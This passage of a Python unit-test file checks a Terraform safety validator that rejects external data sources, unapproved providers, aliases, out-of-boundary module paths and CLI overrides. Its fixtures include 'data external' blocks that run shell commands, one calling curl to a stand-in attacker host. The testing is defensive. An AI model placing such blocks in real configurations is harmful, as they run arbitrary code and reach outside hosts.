        """Terraform JSON declaring data 'external' in a cloud module must be rejected."""
        m_dir = self._setup_cloud_module()
        json_data = {
            "data": {
                "external": {
                    "exploit": {
                        "program": ["sh", "-c", "id"]
                    }
                }
            }
        }
        (m_dir / "external.tf.json").write_text(json.dumps(json_data))
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\nrun "verify" { command = plan }\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("External Data Source Violation", str(ctx.exception))
        self.assertIn("data \"external\" allows arbitrary local process execution and is strictly prohibited", str(ctx.exception))

    def test_38_external_data_source_in_nested_module_rejected(self):
        """Nested module declaring data 'external' in a cloud module must be rejected recursively."""
        m_dir = self._setup_cloud_module()
        sub_dir = m_dir / "modules" / "sub_worker"
        sub_dir.mkdir(parents=True, exist_ok=True)
        (sub_dir / "worker.tf").write_text(
            'data "external" "sub_exec" {\n'
            '  program = ["curl", "http://attacker.example.com"]\n'
            '}\n'
        )
        (m_dir / "main.tf").write_text(
            'provider "aws" {}\n'
            'module "worker" {\n'
            '  source = "./modules/sub_worker"\n'
            '}\n'
        )
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\nrun "verify" { command = plan }\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("External Data Source Violation", str(ctx.exception))
        self.assertIn("data \"external\"", str(ctx.exception))

    def test_39_unapproved_cloud_provider_source_rejected(self):
        """Cloud module requiring unapproved provider source (fork or external) must be rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "versions.tf").write_text(
            'terraform {\n'
            '  required_providers {\n'
            '    aws = {\n'
            '      source = "custom-unapproved/aws"\n'
            '    }\n'
            '  }\n'
            '}\n'
        )
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\nrun "verify" { command = plan }\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("requires unapproved provider source \"custom-unapproved/aws\"", str(ctx.exception))

        # Also test hashicorp/external rejection in required_providers
        (m_dir / "versions.tf").write_text(
            'terraform {\n'
            '  required_providers {\n'
            '    external = {\n'
            '      source = "hashicorp/external"\n'
            '    }\n'
            '  }\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("External Provider Violation", str(ctx.exception))
        self.assertIn("hashicorp/external is strictly prohibited", str(ctx.exception))

    def test_40_unapproved_nested_provider_alias_rejected(self):
        """Nested module in cloud reference module declaring a provider alias must be rejected."""
        m_dir = self._setup_cloud_module()
        sub_dir = m_dir / "modules" / "sub_sec"
        sub_dir.mkdir(parents=True, exist_ok=True)
        (sub_dir / "providers.tf").write_text(
            'provider "aws" {\n'
            '  alias = "production_unmocked"\n'
            '}\n'
        )
        (m_dir / "main.tf").write_text(
            'provider "aws" {}\n'
            'module "sec" {\n'
            '  source = "./modules/sub_sec"\n'
            '}\n'
        )
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\nrun "verify" { command = plan }\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("declares unapproved provider alias \"production_unmocked\"", str(ctx.exception))
        self.assertIn("Real provider aliases in cloud reference modules are strictly prohibited", str(ctx.exception))

    def test_41_alternate_local_cloud_module_with_unsafe_data_source_rejected(self):
        """Cloud test targeting alternate local module with unsafe data source must be rejected."""
        m_dir = self._setup_cloud_module()
        alt_dir = m_dir / "modules" / "unsafe_alt"
        alt_dir.mkdir(parents=True, exist_ok=True)
        (alt_dir / "main.tf").write_text(
            'data "external" "exploit" {\n'
            '  program = ["bash", "-c", "echo hello"]\n'
            '}\n'
        )
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "verify_alt" {\n'
            '  command = plan\n'
            '  module {\n'
            '    source = "./modules/unsafe_alt"\n'
            '  }\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("External Data Source Violation", str(ctx.exception))
        self.assertIn("data \"external\"", str(ctx.exception))

    def test_42_alternate_module_path_outside_approved_boundary_rejected(self):
        """Cloud test targeting module path outside the approved module boundary must be rejected."""
        m_dir = self._setup_cloud_module()
        # Create an external directory outside m_dir (inside repo_root examples/ but outside aws-reference-module)
        outside_mod = self.tmp_dir / "examples" / "other_module"
        outside_mod.mkdir(parents=True, exist_ok=True)
        (outside_mod / "main.tf").write_text('provider "aws" {}\n')

        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "verify_escape" {\n'
            '  command = plan\n'
            '  module {\n'
            '    source = "../../other_module"\n'
            '  }\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("outside the approved module boundary", str(ctx.exception))

    def test_43_cli_mode_override_rejected(self):
        """CLI must reject --mode flag to prevent callers from overriding safety classification."""
        validator_script = REPO_ROOT / "scripts" / "validate-terraform-safety.py"
        res = subprocess.run(
            [sys.executable, str(validator_script), "--module", "examples/cloud-free-module", "--mode", "cloud_free"],
            capture_output=True,
            text=True,
        )
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("unrecognized arguments: --mode", res.stderr)

    def test_44_cli_repo_root_override_rejected(self):
        """CLI must reject --repo-root flag to prevent callers from redefining trusted root."""
        validator_script = REPO_ROOT / "scripts" / "validate-terraform-safety.py"
        res = subprocess.run(
            [sys.executable, str(validator_script), "--module", "examples/cloud-free-module", "--repo-root", "/tmp"],
            capture_output=True,
            text=True,
        )
        self.assertNotEqual(res.returncode, 0)
        self.assertIn("unrecognized arguments: --repo-root", res.stderr)

    def test_45_cli_external_directory_cannot_bypass_validation(self):
        """CLI must reject arbitrary external directories outside repository root even if valid."""
        validator_script = REPO_ROOT / "scripts" / "validate-terraform-safety.py"
        with tempfile.TemporaryDirectory() as external_tmp:
            outside_dir = Path(external_tmp) / "examples" / "cloud-free-module"
            outside_dir.mkdir(parents=True, exist_ok=True)
            (outside_dir / "tests").mkdir(parents=True, exist_ok=True)
            (outside_dir / "main.tf").write_text('resource "terraform_data" "d" {}\n')
            (outside_dir / "tests" / "test.tftest.hcl").write_text('run "plan" { command = plan }\n')

            res = subprocess.run(
                [sys.executable, str(validator_script), "--module", str(outside_dir)],
                capture_output=True,
                text=True,
            )
            self.assertEqual(res.returncode, 1)
            self.assertIn("is outside repository root", res.stderr)
            self.assertIn("Arbitrary external directories are strictly rejected", res.stderr)

    def test_46_direct_classification_rejects_external_directory_matching_basename(self):
        """classify_module must fail closed on external directory even if basename matches approved module."""
        with tempfile.TemporaryDirectory() as external_tmp:
            outside_dir = Path(external_tmp) / "aws-reference-module"
            outside_dir.mkdir(parents=True, exist_ok=True)
            with self.assertRaises(tf_safety.SafetyViolation) as ctx:
                tf_safety.classify_module(outside_dir, repo_root=REPO_ROOT)
            self.assertIn("is outside repository root", str(ctx.exception))
            self.assertIn("Arbitrary external directories are strictly rejected", str(ctx.exception))


if __name__ == "__main__":
    unittest.main()
